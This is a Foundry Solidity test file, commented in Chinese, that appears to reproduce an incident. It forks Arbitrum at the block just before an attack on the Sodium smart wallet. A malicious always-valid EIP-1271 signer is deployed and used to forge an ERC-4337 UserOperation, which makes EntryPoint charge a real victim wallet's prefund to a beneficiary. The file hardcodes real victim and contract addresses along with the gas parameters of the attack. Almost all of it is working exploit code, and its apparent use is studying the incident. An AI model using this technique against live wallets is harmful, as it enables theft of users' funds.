// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.12;

import {IEntryPoint} from "contracts/eip4337/interfaces/IEntryPoint.sol";
import {UserOperation} from "contracts/eip4337/interfaces/UserOperation.sol";
import {Sodium, Transaction} from "contracts/Sodium.sol";
import {SecurityManager} from "contracts/base/SecurityManager.sol";

import {AlwaysValid1271, Rejecting1271} from "../src/PoCHelpers.sol";

interface Vm {
    struct Log {
        bytes32[] topics;
        bytes data;
        address emitter;
    }

    function createSelectFork(string calldata urlOrAlias, uint256 blockNumber)
        external
        returns (uint256);

    function envString(string calldata name) external view returns (string memory);

    function recordLogs() external;

    function getRecordedLogs() external returns (Log[] memory);

    function deal(address account, uint256 newBalance) external;
}

/// Fork 攻击前 Arbitrum 状态，复现伪造 EIP-1271 验签通过后的 prefund 结算。
contract SodiumPrefundDrainTest {
    Vm internal constant VM =
        Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    // 攻击前一块：Arbitrum 483046804
    uint256 internal constant FORK_BLOCK = 483046804;

    address internal constant ENTRYPOINT =
        0x5FF137D4b0FDCD49DcA30c7CF57E578a026d2789;
    address internal constant SODIUM_IMPL =
        0xb5BC46dF04dEe31D219E7664122e29EEd9506b8b;
    address internal constant VICTIM =
        0x65DE72bD1897B017C91f41c86de2B15873320804;

    // 主 PoC / AA24 对照：低、可控的本地 gas 价，避免一次抽干 fork 余额。
    uint256 internal constant GAS_PRICE = 1 gwei;
    uint256 internal constant VERIFICATION_GAS_LIMIT = 300_000;
    uint256 internal constant PRE_VERIFICATION_GAS = 100_000;

    address internal constant BENEFICIARY = address(0xBEEF);

    // 攻击交易 0x7389...d7bc1 中该 victim 一笔 UserOp 的 gas 字段与事件结果。
    // 链上 verificationGasLimit=33550；本地 cold fork 验证更贵，33550 会 AA40，需抬高。
    // 抬高后 requiredPrefund > fork 原余额（≈0.5425 ETH），定量测试需 vm.deal。
    uint256 internal constant ATTACK_VERIFICATION_GAS_LIMIT_ONCHAIN = 33_550;
    uint256 internal constant ATTACK_VERIFICATION_GAS_LIMIT = 80_000;
    uint256 internal constant ATTACK_PRE_VERIFICATION_GAS = 100_000;
    uint256 internal constant ATTACK_GAS_PRICE = 4_061_502_578_060;
    uint256 internal constant ATTACK_ACTUAL_GAS_USED = 132_900;
    uint256 internal constant ATTACK_ACTUAL_GAS_COST =
        539_773_692_624_174_000;

    bytes32 internal constant USER_OP_EVENT_TOPIC =
        keccak256(
            "UserOperationEvent(bytes32,address,address,uint256,bool,uint256,uint256)"
        );

    IEntryPoint internal entryPoint;
    address internal victim;
    AlwaysValid1271 internal evilSigner;

    function setUp() public {
        VM.createSelectFork(VM.envString("FORK_URL"), FORK_BLOCK);

        entryPoint = IEntryPoint(ENTRYPOINT);
        victim = VICTIM;

        // 仅部署本地恶意 EIP-1271；不部署/替换 EntryPoint、Sodium、Proxy。
        evilSigner = new AlwaysValid1271();

        require(ENTRYPOINT.code.length > 0, "entrypoint missing on fork");
        require(SODIUM_IMPL.code.length > 0, "sodium impl missing on fork");
        require(victim.code.length > 0, "victim proxy missing on fork");
        require(
            address(Sodium(payable(victim)).entryPoint()) == ENTRYPOINT,
            "victim not bound to fork EntryPoint"
        );
    }

    function test_PoC_ForkedArbitrumPrefundSettlement() public {
        uint256 victimEthBefore = victim.balance;
        uint256 victimDepositBefore = entryPoint.balanceOf(victim);
        uint256 beneficiaryBefore = BENEFICIARY.balance;
        uint256 nonceBefore = entryPoint.getNonce(victim, 0);

        require(
            victimEthBefore + victimDepositBefore > 0,
            "victim has no ETH/deposit to settle"
        );

        UserOperation memory op = _forgedUserOperation(
            address(evilSigner),
            VERIFICATION_GAS_LIMIT,
            PRE_VERIFICATION_GAS,
            GAS_PRICE
        );
        UserOperation[] memory ops = new UserOperation[](1);
        ops[0] = op;

        VM.recordLogs();
        // 由测试合约扮演 bundler；写入仅落在本地 fork overlay。
        entryPoint.handleOps(ops, payable(BENEFICIARY));

        uint256 victimEthAfter = victim.balance;
        uint256 victimDepositAfter = entryPoint.balanceOf(victim);
        uint256 beneficiaryAfter = BENEFICIARY.balance;
        uint256 nonceAfter = entryPoint.getNonce(victim, 0);

        // 1) 验签通过：未因 AA24 回滚，且 nonce 前进。
        require(nonceAfter == nonceBefore + 1, "nonce did not advance");

        // 2) beneficiary 收到 gas 结算。
        require(
            beneficiaryAfter > beneficiaryBefore,
            "beneficiary did not receive gas settlement"
        );

        // 3) victim 原生 ETH 或 EntryPoint deposit 减少。
        require(
            victimEthAfter + victimDepositAfter <
                victimEthBefore + victimDepositBefore,
            "victim did not pay prefund"
        );

        // 4) callGasLimit=0：业务阶段失败（success == false）。
        require(
            _userOpSuccessFromLogs() == false,
            "expected UserOperationEvent.success == false"
        );

        // 5) 恶意 session 不应因零 call gas 被真正写入。
        (bool sessionExists, ) = Sodium(payable(victim)).isSessionOwner(
            address(evilSigner)
        );
        require(
            !sessionExists,
            "session was unexpectedly added despite zero call gas"
        );

        // 6) 使用的是 fork 上真实地址，而非本地 new 出来的副本。
        require(address(entryPoint) == ENTRYPOINT, "not fork EntryPoint");
        require(victim == VICTIM, "not fork victim proxy");
    }

    /// 用攻击交易同款 gas 单价与 gas 字段，定量验证该 victim 的结算会计闭合。
    /// signer 仍用本地 AlwaysValid1271（不要求合约 B 地址）。
    function test_QuantitativePrefundSettlementAccounting() public {
        uint256 requiredPrefund = (ATTACK_VERIFICATION_GAS_LIMIT +
            ATTACK_PRE_VERIFICATION_GAS) * ATTACK_GAS_PRICE;
        // 原余额 ≈0.5425 ETH 只够链上 vgas=33550 的 prefund；本地须抬高 vgas 以免 AA40，
        // 抬高后 prefund ≈0.73 ETH，超出原余额，故 deal 补足。
        VM.deal(victim, requiredPrefund + 1 ether);

        uint256 victimTotalBefore = _victimTotalBalance();
        uint256 beneficiaryBefore = BENEFICIARY.balance;
        require(victimTotalBefore > 0, "victim has no ETH/deposit to settle");

        UserOperation memory op = _forgedUserOperation(
            address(evilSigner),
            ATTACK_VERIFICATION_GAS_LIMIT,
            ATTACK_PRE_VERIFICATION_GAS,
            ATTACK_GAS_PRICE
        );
        require(
            op.verificationGasLimit > ATTACK_VERIFICATION_GAS_LIMIT_ONCHAIN,
            "local verification gas should exceed on-chain 33550"
        );
        require(
            ATTACK_ACTUAL_GAS_COST ==
                ATTACK_ACTUAL_GAS_USED * ATTACK_GAS_PRICE,
            "attack gas constants inconsistent"
        );

        UserOperation[] memory ops = new UserOperation[](1);
        ops[0] = op;

        VM.recordLogs();
        entryPoint.handleOps(ops, payable(BENEFICIARY));

        uint256 victimTotalAfter = _victimTotalBalance();
        uint256 beneficiaryAfter = BENEFICIARY.balance;
        (bool success, uint256 actualGasCost, uint256 actualGasUsed) =
            _userOpResultFromLogs();

        require(!success, "expected UserOperationEvent.success == false");
        require(actualGasUsed > 0, "actualGasUsed is zero");
        require(
            actualGasCost == actualGasUsed * ATTACK_GAS_PRICE,
            "settlement not priced at attack gas price"
        );
        require(
            beneficiaryAfter - beneficiaryBefore == actualGasCost,
            "beneficiary settlement differs from event"
        );
        require(
            victimTotalBefore - victimTotalAfter == actualGasCost,
            "victim loss differs from settlement"
        );
        // cold fork 下 actualGasUsed 不必逐 gas 等于链上 132900，但应同量级。
        require(
            actualGasUsed >= ATTACK_ACTUAL_GAS_USED / 2 &&
                actualGasUsed <= ATTACK_ACTUAL_GAS_USED * 2,
            "actualGasUsed far from attack magnitude"
        );
    }

    function test_Control_Rejecting1271_RevertsWithAA24() public {
        Rejecting1271 rejecting = new Rejecting1271();

        uint256 beneficiaryBefore = BENEFICIARY.balance;
        uint256 nonceBefore = entryPoint.getNonce(victim, 0);

        UserOperation memory op = _forgedUserOperation(
            address(rejecting),
            VERIFICATION_GAS_LIMIT,
            PRE_VERIFICATION_GAS,
            GAS_PRICE
        );
        UserOperation[] memory ops = new UserOperation[](1);
        ops[0] = op;

        try entryPoint.handleOps(ops, payable(BENEFICIARY)) {
            revert("expected handleOps to revert");
        } catch (bytes memory reason) {
            // FailedOp(..., "AA24 signature error") 或带 AA24 的字符串
            require(_bytesContainsAa24(reason), "expected AA24 signature error");
        }

        require(
            BENEFICIARY.balance == beneficiaryBefore,
            "beneficiary should be unchanged"
        );
        require(
            entryPoint.getNonce(victim, 0) == nonceBefore,
            "nonce should be unchanged"
        );
    }

    function _forgedUserOperation(
        address signer,
        uint256 verificationGasLimit,
        uint256 preVerificationGas,
        uint256 gasPrice
    ) internal view returns (UserOperation memory op) {
        SecurityManager.AddSession memory addSession = SecurityManager
            .AddSession({
            sessionKey: signer,
            sessionUniqueId: 0x11223344,
            sessionExpires: uint64(block.timestamp + 1 days)
        });

        Transaction[] memory transactions = new Transaction[](0);

        bytes memory callData = abi.encodeWithSelector(
            Sodium.executeWithSodiumAuthSession.selector,
            addSession,
            hex"00",
            transactions
        );

        op = UserOperation({
            sender: victim,
            nonce: entryPoint.getNonce(victim, 0),
            initCode: hex"",
            callData: callData,
            callGasLimit: 0,
            verificationGasLimit: verificationGasLimit,
            preVerificationGas: preVerificationGas,
            maxFeePerGas: gasPrice,
            maxPriorityFeePerGas: gasPrice,
            paymasterAndData: hex"",
            signature: abi.encodePacked(bytes1(0x01), signer, bytes1(0x00))
        });
    }

    function _victimTotalBalance() internal view returns (uint256) {
        return victim.balance + entryPoint.balanceOf(victim);
    }

    function _userOpSuccessFromLogs() internal returns (bool success) {
        (success, , ) = _userOpResultFromLogs();
    }

    function _userOpResultFromLogs()
        internal
        returns (
            bool success,
            uint256 actualGasCost,
            uint256 actualGasUsed
        )
    {
        Vm.Log[] memory logs = VM.getRecordedLogs();
        bool found;

        for (uint256 i = 0; i < logs.length; i++) {
            if (
                logs[i].emitter == ENTRYPOINT &&
                logs[i].topics.length == 4 &&
                logs[i].topics[0] == USER_OP_EVENT_TOPIC &&
                address(uint160(uint256(logs[i].topics[2]))) == victim
            ) {
                // data = abi.encode(nonce, success, actualGasCost, actualGasUsed)
                (, success, actualGasCost, actualGasUsed) = abi.decode(
                    logs[i].data,
                    (uint256, bool, uint256, uint256)
                );
                found = true;
            }
        }

        require(found, "UserOperationEvent not found");
    }

    function _bytesContainsAa24(bytes memory data)
        internal
        pure
        returns (bool)
    {
        // 在 revert data 中搜索 ASCII "AA24"
        if (data.length < 4) return false;
        for (uint256 i = 0; i + 3 < data.length; i++) {
            if (
                data[i] == "A" &&
                data[i + 1] == "A" &&
                data[i + 2] == "2" &&
                data[i + 3] == "4"
            ) {
                return true;
            }
        }
        return false;
    }
}
